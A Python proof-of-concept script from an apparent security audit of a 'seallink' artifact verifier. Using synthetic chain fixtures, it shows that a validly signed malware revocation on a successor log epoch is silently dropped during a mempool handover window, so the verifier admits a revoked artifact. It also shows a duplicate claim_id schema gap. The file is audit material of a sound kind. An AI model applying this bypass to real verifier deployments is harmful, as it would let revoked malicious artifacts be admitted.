#!/usr/bin/env python3
"""PoC for H-S4-15 (Class I — HIGH): Post-Handover Provisional Gossip Veto Dropped During
Mempool/Maturing Handover Window (BOTH `standard` AND `hardened` Modes!) + Duplicate `claim_id` Schema Gap.

Normative Citations & Code Locations:
  - profiles/PROFILE-artifact-v1.md §2 item 2 (L30): provisional gossip deny-wins scoping.
  - tools/seallink_verifier.py:verify_artifact_ticket (L14585-14597):
      for g_role, g_ak, g_dk, g_sseq, g_lid in valid_gossip_vetoes:
          p_lids = pinned_actor_lids.get((g_role, g_ak), set())
          a_lids = verified_actor_valid_lids.get((g_role, g_ak), set())
          if p_lids and a_lids and g_lid not in (p_lids | a_lids):
              continue
  - schemas/credential.schema.json#/$defs/NotaryAct (L206-221): permits duplicate `claim_id` in `details.claims[]`.

What this PoC proves empirically against unmodified tools/seallink_verifier.py (Draft 2020-12 ON):
  1. POSITIVE EXPLOIT (Class I HIGH — Provisional Gossip Veto Silently Dropped in BOTH `standard` AND `hardened` Modes!):
     - Trusted notary N1 pins `log_id = L1`. N1 issued a "pass" notarization for artifact `X` at `L1 seq=1`
       (non-terminal, confirmed at h=749001).
     - N1 then terminates `L1` at `seq=2` (handover terminal -> `L1_new`) in the mempool (`in_mempool=True`,
       or maturing under `operator_min_depth=6`), discovers `X` is malware, and broadcasts an urgent validly
       `link.notary`-signed provisional gossip revocation `seallink-log-revocation/1` with
       `denial_key = "target:<target_id>|*"` and `log_id = L1_new`!
     - Attacker submits a ticket using N1's still-accepted `L1 seq=1` checkpoint (accepted during mempool/maturing
       grace per SPEC-05 §6 L176!).
     - Because `L1 seq=1` is NOT terminal, `a_lids = {L1}` does NOT include `L1_new` -> L14588 skips the
       validly signed `target:<target_id>|*` malware veto -> `verify_artifact_ticket` RETURNS **`ADMIT`** IN
       BOTH `standard` AND `hardened` MODES (even at default `operator_min_depth = 1`)!!
  2. NEGATIVE CONTROL:
     - When N1's emergency provisional gossip revocation carries `log_id = L1` (same epoch),
       `verify_artifact_ticket` cleanly refuses **`ARTIFACT_POLICY_DENIED`**!
  3. CLASS II SCHEMA GAP (Duplicate `claim_id` in `NotaryAct.details.claims[]`):
     - A `NotaryAct` carrying two identical `claim_id = "seallink/malware-scan"` entries (one `"fail"` + one `"pass"`,
       or two `"pass"` entries) PASSES strict Draft 2020-12 `schemas/credential.schema.json#/$defs/NotaryAct`,
       whereas `tools/seallink_verifier.py` L14437-14449 defends via `set()` deduplication & fail-first break!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-15:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-15-h:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now,
        "clock_watermark": now - 100, "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10], "best_header_height": tip_h,
        "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(tip_h - 2500), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
        "_fund_txid": ftx, "_fund_k": fk,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None) -> None:
    ch["txs"][txid] = {
        "block_hash": _bh(h), "block_time": ch["block_times"][str(h)], "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)], "outputs": copy.deepcopy(outs),
    }


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, operator_min_depth=1, enabled_modules=ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)
    ch = _make_chain()

    n1_o, n1_k, n1_s = _kp("n1-o"), _kp("n1-k"), _kp("n1-s")
    n1_reg = {"txid": _h32("n1-reg"), "vout": 0}
    rec = make_name_history("id/notary1", n1_reg, n1_o["owner_pol"], {"link": {"notary": n1_k["xonly"]}}, first_height=748000, update_height=748500)
    for u in rec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"]["id/notary1"] = rec

    n1_pin = {"name": "id/notary1", "registration": n1_reg}
    n1_rpin = {"name": "id/notary1", "owner_policy": n1_o["owner_pol"], "registration": n1_reg, "role_policy": {"m": 1, "pks": [n1_k["xonly"]]}}

    art_id = {"digest": _h32("malware-artifact"), "scheme": "sha256"}
    tid = sl.artifact_target_id(art_id)

    g1_tx = _h32("n1-gen")
    _add_tx(ch, g1_tx, 749000, {"0": {"script_pubkey_hex": n1_s["p2wpkh_spk"], "value_sat": 1000}})
    g1_op = {"txid": g1_tx, "vout": 0}
    l1 = sl.compute_log_id("main", GENESIS, "notary", "id/notary1", n1_reg, g1_op)

    na1 = sl.sign_envelope({
        "act_kind": "artifact-notarization", "attested_at": ch["now"] - 60,
        "details": {"artifact_identity": art_id, "claims": [{"claim_id": "seallink/malware-scan", "verdict": "pass"}], "kind": "artifact-notarization"},
        "genesis": GENESIS, "lifecycle": "log_tracked", "log_id": l1, "network": "main",
        "notary": n1_rpin, "target_sha256": tid, "tip_hash": ch["tip_hash"], "tip_height": ch["tip_height"],
        "type": "seallink-notary/1",
    }, [n1_k["sk"]])
    na1_leaf = sl.log_entry_digest(0x01, sl.content_addr(na1))
    broot1, bproofs1 = sl.build_log_batch_root([na1_leaf])

    # L1 seq=1 (non-terminal, confirmed at h=749001)
    cp1 = sl.sign_envelope({
        "batch_count": 1, "batch_root": broot1, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": g1_op, "issuer": n1_rpin, "log_id": l1, "network": "main",
        "next_log_policy": n1_s["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": g1_op,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }, [n1_k["sk"]])
    sid1 = sl.checkpoint_state_id(cp1["payload"])
    tx_cp1 = _h32("n1-cp1")

    # L1 seq=2 (terminal handover -> L1_new) is in MEMPOOL!
    cp2_term = sl.sign_envelope({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([sl.ckpt_leaf(1, sid1)]).hex(),
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": g1_op, "handover_next_policy": n1_s["owner_pol"], "handover_next_vout": 1,
        "issuer": n1_rpin, "log_id": l1, "network": "main", "prev_checkpoint_id": sid1,
        "prev_log_outpoint": {"txid": tx_cp1, "vout": 1}, "role": "notary", "seq": 2, "terminal": True,
        "type": "seallink-log-checkpoint/1",
    }, [n1_k["sk"]])
    tx_cp2_mempool = _h32("n1-cp2-mempool")
    l1_new = sl.compute_log_id("main", GENESIS, "notary", "id/notary1", n1_reg, {"txid": tx_cp2_mempool, "vout": 1}, predecessor_log_id=l1, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)

    _add_tx(ch, tx_cp1, 749001, {
        "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1)).hex(), "value_sat": 0},
        "1": {"script_pubkey_hex": n1_s["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": tx_cp2_mempool},
    }, inputs=[_w_in(ch, g1_tx, 0, n1_s)])
    ch["txs"][g1_tx]["outputs"]["0"]["spent_by_txid"] = tx_cp1
    ch["txs"][tx_cp2_mempool] = {
        "in_mempool": True,
        "inputs": [_w_in(ch, tx_cp1, 1, n1_s)],
        "outputs": {
            "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp2_term)).hex(), "value_sat": 0},
            "1": {"script_pubkey_hex": n1_s["p2wpkh_spk"], "value_sat": 1000},
        },
    }

    # N1 discovers malware and broadcasts VALIDLY link.notary-signed emergency provisional gossip veto on L1_new!
    gossip_veto_l1_new = sl.sign_envelope({
        "denial_key": f"target:{tid}|*", "genesis": GENESIS, "issued_at": ch["now"] - 5,
        "issuer": n1_rpin, "log_id": l1_new, "network": "main", "reason_code": "malware",
        "role": "notary", "state_seq": 1, "type": "seallink-log-revocation/1",
    }, [n1_k["sk"]])
    assert validate_against_schema("schemas/log.schema.json#/$defs/LogRevocation", gossip_veto_l1_new) is None

    tkt = {
        "artifact_identity": art_id, "genesis": GENESIS, "network": "main",
        "notarizations": [{
            "act_smt_proof": sl.smt_prove({}, f"act:{sl.object_id(na1['payload'])}|*"),
            "batch_proof": bproofs1[na1_leaf], "checkpoint": cp1, "checkpoint_txid": tx_cp1,
            "notary_act": na1, "target_smt_proof": sl.smt_prove({}, f"target:{tid}|*"),
        }],
        "target_sha256": tid, "type": "seallink-ticket/1",
    }
    assert validate_against_schema("schemas/profile-artifact.schema.json#/$defs/ArtifactTicket", tkt) is None

    # POSITIVE EXPLOIT: BOTH `standard` AND `hardened` modes SILENTLY DROP N1's emergency gossip malware veto & ADMIT!
    for mode in ("standard", "hardened"):
        pol = {
            "allow_reinstatement": False, "mode": mode, "quorum_m": 1,
            "required_claims": ["seallink/malware-scan"],
            "trusted_notaries": [{"log_id": l1, "notary_pin": n1_pin}],
        }
        assert validate_against_schema("schemas/profile-artifact.schema.json#/$defs/GatekeeperPolicy", pol) is None
        res_exp = v.verify_artifact_ticket(tkt, pol, _clean_ch(ch), provisional_revocations=[gossip_veto_l1_new])
        assert res_exp.verdict == "ADMIT", f"Expected gossip-drop ADMIT in {mode} mode, got {res_exp}"

    # NEGATIVE CONTROL: Same gossip veto on L1 (same epoch) cleanly refuses ARTIFACT_POLICY_DENIED!
    gossip_veto_l1 = sl.sign_envelope({**gossip_veto_l1_new["payload"], "log_id": l1}, [n1_k["sk"]])
    pol_h = {
        "allow_reinstatement": False, "mode": "hardened", "quorum_m": 1,
        "required_claims": ["seallink/malware-scan"],
        "trusted_notaries": [{"log_id": l1, "notary_pin": n1_pin}],
    }
    res_ctrl = v.verify_artifact_ticket(tkt, pol_h, _clean_ch(ch), provisional_revocations=[gossip_veto_l1])
    assert res_ctrl.verdict == "REFUSE" and res_ctrl.refusal_code == "ARTIFACT_POLICY_DENIED", res_ctrl

    # CLASS II SCHEMA GAP: Duplicate claim_id in NotaryAct.details.claims[] passes Draft 2020-12 schema!
    na_dup_claims = sl.sign_envelope({
        **na1["payload"],
        "details": {
            "artifact_identity": art_id,
            "claims": [
                {"claim_id": "seallink/malware-scan", "verdict": "fail"},
                {"claim_id": "seallink/malware-scan", "verdict": "pass"},
            ],
            "kind": "artifact-notarization",
        },
    }, [n1_k["sk"]])
    assert validate_against_schema("schemas/credential.schema.json#/$defs/NotaryAct", na_dup_claims) is None

    print("PASS H-S4-15 (Class I HIGH): Validly link.notary-signed emergency provisional gossip malware veto on "
          "successor epoch L1_new was SILENTLY DROPPED in BOTH standard & hardened modes (ADMIT!) during L1->L1_new "
          "mempool handover grace (L14588), while same-epoch control refused ARTIFACT_POLICY_DENIED; also confirmed "
          "duplicate claim_id schema gap in NotaryAct.details.claims[].")


if __name__ == "__main__":
    main()
